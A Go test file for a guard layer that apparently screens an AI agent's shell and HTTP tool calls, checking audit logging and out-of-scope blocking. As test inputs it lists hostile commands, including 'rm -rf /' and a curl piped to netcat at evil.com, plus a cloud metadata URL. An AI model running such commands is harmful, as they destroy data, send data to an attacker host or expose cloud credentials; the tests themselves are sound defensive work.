package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestGuard_StructuredBlockAttribution(t *testing.T) {
	se := NewScopeEngine(ScopePolicy{
		Name:               "test-roe",
		AllowedDomains:     []string{"allowed.example.com"},
		AllowUnlistedHosts: false,
		BlockedCIDRs:       DefaultBlockedCIDRs(),
	})
	g := NewWithScope(nil, se)

	var seen []GuardBlockAttribution
	g.SetOnBlock(func(attr GuardBlockAttribution) {
		seen = append(seen, attr)
	})

	input, _ := json.Marshal(map[string]string{"url": "http://169.254.169.254/latest/meta-data/"})
	blocked, reason, _ := g.Hooks().PreToolUse(context.Background(), "http_request", input)
	if !blocked {
		t.Fatal("expected out-of-scope metadata target to be blocked")
	}
	if len(seen) != 1 || seen[0].Class != BlockClassScopeRoE || seen[0].Recoverable {
		t.Fatalf("unexpected block attribution: %+v", seen)
	}
	if attrs := g.BlockAttributions(); len(attrs) != 1 || attrs[0].FailureHint != string(BlockClassScopeRoE) {
		t.Fatalf("expected persisted block attribution slice, got %+v", attrs)
	}
	if reason == "" {
		t.Fatal("expected non-empty block message")
	}
}

var _ = hook.PreToolUse
